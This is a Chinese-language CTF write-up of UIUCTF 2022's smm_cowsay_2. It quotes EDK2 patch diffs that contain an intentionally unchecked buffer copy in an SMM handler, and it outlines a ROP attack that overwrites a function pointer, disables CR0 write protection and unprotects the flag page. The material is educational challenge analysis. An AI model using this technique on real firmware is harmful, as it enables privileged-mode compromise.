# UIUCTF 2022-smm_cowsay_2

## 题目描述

We asked that engineer to fix the issue, but I think he may have left a backdoor disguised as debugging code.

## 总览

文件结构和cowsay1的一模一样。运行后和cowsay1一样的输出，也有system table和shellcode地址。直接看patches文件吧。

差别的话，首先edk2的5文件里把页表都开了读保护，不像上一道题rwx都开了。

```c++
+
+  // Flag must not be seen
+  SmmSetMemoryAttributes (
+    0x44440000,
+    EFI_PAGES_TO_SIZE(1),
+    EFI_MEMORY_RP
+    );
 }

 /**
diff --git a/UefiCpuPkg/PiSmmCpuDxeSmm/X64/PageTbl.c b/UefiCpuPkg/PiSmmCpuDxeSmm/X64/PageTbl.c
index 538394f239..0e5a6bf94b 100644
--- a/UefiCpuPkg/PiSmmCpuDxeSmm/X64/PageTbl.c
+++ b/UefiCpuPkg/PiSmmCpuDxeSmm/X64/PageTbl.c
@@ -1172,6 +1172,16 @@ SmiPFHandler (
       CpuDeadLoop ();
       goto Exit;
     }
+
+    if ((PFAddress >= 0x44440000 && PFAddress < 0x44440000 + EFI_PAGES_TO_SIZE(1))) {
+      DumpCpuContext (InterruptType, SystemContext);
+      DEBUG ((DEBUG_ERROR, "Access to flag forbidden (0x%lx)!\n", PFAddress));
+      DEBUG_CODE (
+        DumpModuleInfoByIp ((UINTN)SystemContext.SystemContextX64->Rip);
+      );
+      CpuDeadLoop ();
+      goto Exit;
+    }
   }
```

binexec里的cowsay基本没改

```c++
+VOID
+Cowsay (
+  IN CONST CHAR16 *Message
+  )
+{
+  EFI_SMM_COMMUNICATE_HEADER *Buffer;
+  UINTN MessageLen = StrLen(Message) * sizeof(CHAR16);
+
+  Buffer = AllocateRuntimeZeroPool(sizeof(*Buffer) + MessageLen);
+  if (!Buffer)
+    return;
+
+  Buffer->HeaderGuid = gEfiSmmCowsayCommunicationGuid;
+  Buffer->MessageLength = MessageLen;
+  CopyMem(Buffer->Data, Message, MessageLen);
+
+  mSmmCommunication->Communicate(
+    mSmmCommunication,
+    Buffer,
+    NULL
+  );
+
+  FreePool(Buffer);
+}
```

但是SmmCowsay里面代码发生了改变

```c++
+EFI_STATUS
+EFIAPI
+SmmCowsayHandler (
+  IN EFI_HANDLE  DispatchHandle,
+  IN CONST VOID  *Context         OPTIONAL,
+  IN OUT VOID    *CommBuffer      OPTIONAL,
+  IN OUT UINTN   *CommBufferSize  OPTIONAL
+  )
+{
+  EFI_STATUS Status;
+  UINTN TempCommBufferSize;
+  UINT64 Canary;
+
+  DEBUG ((DEBUG_INFO, "SmmCowsay SmmCowsayHandler Enter\n"));
+
+  if (!CommBuffer || !CommBufferSize)
+    return EFI_SUCCESS;
+
+  TempCommBufferSize = *CommBufferSize;
+
+  if (!AsmRdRand64(&Canary))
+    return EFI_SUCCESS;
+  mDebugData.Canary = Canary;
+
+  Status = SmmCopyMemToSmram(mDebugData.Message, CommBuffer, TempCommBufferSize); <==========一眼栈溢出
+  if (EFI_ERROR(Status))
+    goto out;
+
+  if (mDebugData.Canary != Canary) { <===========检查canary
+    // We probably overrun into libraries. Don't trust anything. Make triple fault here.
+    while (TRUE) {
+      __asm__ __volatile__ (
+        "push $0\n"
+        "push $0\n"
+        "lidt (%%rsp)\n"
+        "add $16,%%rsp\n"
+        "ud2\n"
+        : : : "memory"
+      );
+    }
+  }
+
+  if (mDebugData.Icebp) {  <===========检查
+    // If you define WANT_ICEBP in QEMU you actually get a breakpoint right here.
+    // Have fun playing with SMM.  <=========可以用来打smm的断点
+    __asm__ __volatile__ (
+      ".byte 0xf1" // icebp / int1
+      : : : "memory"
+    );
+  }
+
+  SetMem(mDebugData.Message, sizeof(mDebugData.Message), 0); <===========清零
+
+  mDebugData.CowsayFunc(CommBuffer, TempCommBufferSize); <===========cowsay函数调用
+
+out:
+  DEBUG ((DEBUG_INFO, "SmmCowsay SmmCowsayHandler Exit\n"));
+
+  return EFI_SUCCESS;
+}
```

比较明显的一个栈溢出

```
SmmCopyMemToSmram(mDebugData.Message, CommBuffer, TempCommBufferSize);
```

commbuffer再次没做长度检查。此处mDebugData的结构体如下

```c++
+struct {
+  CHAR16 Message[200];
+  VOID EFIAPI (* volatile CowsayFunc)(IN CONST CHAR16 *Message, IN UINTN MessageLen);
+  BOOLEAN volatile Icebp;
+  UINT64 volatile Canary;
+} mDebugData;
+
```

输入400byte数据后可以溢出到后面的成员变量。后面甚至是被初始化成cowsay的函数指针。首先想到的就是构造ROP链，设置cr0寄存器把页表的写保护关掉，把flag区域的读保护关掉，然后读取。

# 参考

<https://uefi.org/specs/UEFI/2.9_A>

<https://github.com/tianocore/edk2/>

<https://pagabuc.me/blog/smm-cowsay-1-and-2-uiuctf-2022>

<https://toh.necst.it/uiuctf/pwn/system/x86/rop/UIUCTF-2022-SMM-Cowsay/>

<https://github.com/tianocore/edk2/blob/7c0ad2c33810ead45b7919f8f8d0e282dae52e71/MdeModulePkg/Core>
